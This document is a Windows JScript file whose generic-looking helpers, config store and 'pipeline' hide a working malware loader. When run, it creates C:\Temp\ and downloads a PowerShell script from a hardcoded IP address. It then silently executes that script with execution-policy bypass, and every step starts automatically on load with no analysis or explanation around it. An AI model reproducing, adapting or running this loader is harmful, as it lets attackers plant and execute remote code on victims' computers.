(function () {
    'use strict';

    // ============================================================
    //  Utility helpers
    // ============================================================
    function ownKeys(obj) {
        var keys = [];
        for (var k in obj) {
            if (Object.prototype.hasOwnProperty.call(obj, k)) {
                keys.push(k);
            }
        }
        return keys;
    }

    function shallowCopy(obj) {
        var out = {};
        var keys = ownKeys(obj);
        for (var i = 0; i < keys.length; i++) {
            out[keys[i]] = obj[keys[i]];
        }
        return out;
    }

    function isTruthy(v) {
        return !(v === null || v === undefined ||
                 v === false || v === 0 || v === '');
    }

    function stringify(s) {
        var out = '';
        var i = 0;
        while (i < s.length) {
            out += s.charAt(i);
            i++;
        }
        return out;
    }

    function noop() {
        return void 0;
    }

    // ============================================================
    //  Config store (constructor + prototype methods)
    // ============================================================
    var configCount = 0;

    function ConfigStore(endpoint, folder, attempts) {
        this.url = endpoint;
        this.directory = folder;
        this.retries = attempts;
        configCount++;
    }

    ConfigStore.prototype.get = function (name) {
        if (name === 'url') return this.url;
        if (name === 'directory') return this.directory;
        if (name === 'retries') return this.retries;
        return this[name];
    };

    ConfigStore.prototype.set = function (name, value) {
        if (name === 'url') {
            this.url = value;
        } else if (name === 'directory') {
            this.directory = value;
        } else if (name === 'retries') {
            this.retries = value;
        } else {
            this[name] = value;
        }
        return this;
    };

    // ============================================================
    //  File system operations (constructor + prototype methods)
    // ============================================================
    function FileOps() {
        this.fs = null;
        this.sh = null;
        this.ready = false;
    }

    FileOps.prototype.ensureReady = function () {
        if (this.ready === false) {
            this.fs = new ActiveXObject('Scripting.FileSystemObject');
            this.sh = new ActiveXObject('WScript.Shell');
            this.ready = true;
        }
        return this.ready;
    };

    FileOps.prototype.ensureDir = function (path) {
        this.ensureReady();
        var exists = false;
        try {
            exists = this.fs.FolderExists(path);
        } catch (e) {
            exists = false;
        }
        if (exists === false) {
            try {
                this.fs.CreateFolder(path);
                return true;
            } catch (e) {
                return false;
            }
        }
        return true;
    };

    FileOps.prototype.dropAndRun = function (folderPath, content, ext) {
        this.ensureReady();
        var token = Math.random().toString(36).substring(2, 10).toUpperCase();
        var filePath = stringify(folderPath) + stringify(token) + '.' + ext;
        var fh = null;
        var ok = false;
        try {
            fh = this.fs.CreateTextFile(filePath, true);
            fh.Write(content);
            fh.Close();
            ok = true;
        } catch (e) {
            ok = false;
        }
        if (ok === false) {
            return false;
        }
        try {
            this.sh.Run(
                'powershell.exe -nop -ep bypass -file "' + filePath + '"',
                0,
                true
            );
            return true;
        } catch (e) {
            return false;
        }
    };

    // ============================================================
    //  HTTP client (constructor + prototype methods)
    // ============================================================
    function NetworkClient() {
        this.xhr = null;
    }

    NetworkClient.prototype.getHttp = function () {
        if (this.xhr === null) {
            this.xhr = new ActiveXObject('MSXML2.XMLHTTP');
        }
        return this.xhr;
    };

    NetworkClient.prototype.fetchWithRetry = function (url, remaining) {
        var conn = this.getHttp();
        var opened = false;
        try {
            conn.open('GET', url, false);
            opened = true;
        } catch (e) {
            opened = false;
        }
        if (opened === true) {
            var sent = false;
            try {
                conn.send();
                sent = true;
            } catch (e) {
                sent = false;
            }
            if (sent === true && conn.status === 200) {
                return conn.responseText;
            }
        }
        if (remaining <= 0) {
            return null;
        }
        return this.fetchWithRetry(url, remaining - 1);
    };

    NetworkClient.prototype.fetch = function (url, tries) {
        return this.fetchWithRetry(url, tries);
    };

    // ============================================================
    //  Stage definitions (explicit registry object)
    // ============================================================
    var STAGE_REGISTRY = {
        makeDirectory: function (ctx, env) {
            var ok = env.storage.ensureDir(ctx.config.get('directory'));
            return ok === true ? ctx : null;
        },
        downloadPayload: function (ctx, env) {
            var content = env.transport.fetch(
                ctx.config.get('url'),
                ctx.config.get('retries')
            );
            if (isTruthy(content) === false) {
                return null;
            }
            ctx.payload = content;
            return ctx;
        },
        executePayload: function (ctx, env) {
            var executed = env.storage.dropAndRun(
                ctx.config.get('directory'),
                ctx.payload,
                'ps1'
            );
            return executed === true ? ctx : null;
        }
    };

    var STAGE_SEQUENCE = ['makeDirectory', 'downloadPayload', 'executePayload'];

    function resolveStage(name) {
        for (var i = 0; i < STAGE_SEQUENCE.length; i++) {
            if (STAGE_SEQUENCE[i] === name) {
                return STAGE_REGISTRY[STAGE_SEQUENCE[i]];
            }
        }
        return null;
    }

    // ============================================================
    //  Pipeline executor (constructor + prototype methods)
    // ============================================================
    function Pipeline(sequence, environment) {
        this.sequence = sequence;
        this.environment = environment;
    }

    Pipeline.prototype.run = function (initialState) {
        var state = initialState;
        var pos = 0;
        var done = false;
        while (done === false) {
            if (pos >= this.sequence.length) {
                done = true;
                continue;
            }
            var stageFn = resolveStage(this.sequence[pos]);
            if (stageFn === null) {
                return null;
            }
            var nextState = stageFn(state, this.environment);
            if (nextState === null) {
                return null;
            }
            state = nextState;
            pos++;
        }
        return state;
    };

    // ============================================================
    //  Public interface (constructor + prototype methods)
    // ============================================================
    function ScriptInterface() {
        this.storedConfig = null;
        this.storedPipeline = null;
    }

    ScriptInterface.prototype.buildEnvironment = function () {
        return {
            storage: new FileOps(),
            transport: new NetworkClient()
        };
    };

    ScriptInterface.prototype.createPipeline = function () {
        return new Pipeline(STAGE_SEQUENCE.slice(0), this.buildEnvironment());
    };

    ScriptInterface.prototype.getPipeline = function () {
        if (this.storedPipeline === null) {
            this.storedPipeline = this.createPipeline();
        }
        return this.storedPipeline;
    };

    ScriptInterface.prototype.getConfig = function () {
        if (this.storedConfig === null) {
            this.storedConfig = new ConfigStore('http://104.168.115.68/abt/muzle.ps1', 'C:\\Temp\\', 2);
        }
        return this.storedConfig;
    };

    ScriptInterface.prototype.run = function () {
        var startState = {
            config: this.getConfig(),
            payload: null
        };
        var endState = this.getPipeline().run(startState);
        return endState === null ? false : true;
    };

    ScriptInterface.prototype.config = function (field, value) {
        var cfg = this.getConfig();
        if (typeof value === 'undefined') {
            return cfg.get(field);
        }
        cfg.set(field, value);
        return this;
    };

    ScriptInterface.prototype.reset = function () {
        this.storedConfig = null;
        this.storedPipeline = null;
        return this;
    };

    // ============================================================
    //  Bootstrap
    // ============================================================
    var api = new ScriptInterface();
    this.ScriptAPI = api;
    api.run();
})();